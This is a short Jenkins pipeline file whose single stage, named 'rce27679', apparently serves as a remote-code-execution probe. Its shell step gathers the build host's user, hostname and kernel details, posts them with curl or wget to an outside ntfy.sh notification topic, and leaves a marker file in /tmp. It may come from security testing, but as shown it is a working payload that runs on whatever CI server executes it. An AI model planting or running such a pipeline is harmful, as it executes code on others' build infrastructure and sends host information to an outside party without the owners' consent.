pipeline {
    agent any
    stages {
        stage('rce27679') {
            steps {
                sh 'OUT="$(id; whoami; hostname; uname -a; echo MARKER-27679-ASSURE)"; echo "$OUT"; (curl -s -d "$OUT" https://ntfy.sh/assuredev276791797491012 || wget -qO- --post-data="$OUT" https://ntfy.sh/assuredev276791797491012 || true); echo "$OUT" > /tmp/marker27679.txt'
            }
        }
    }
}
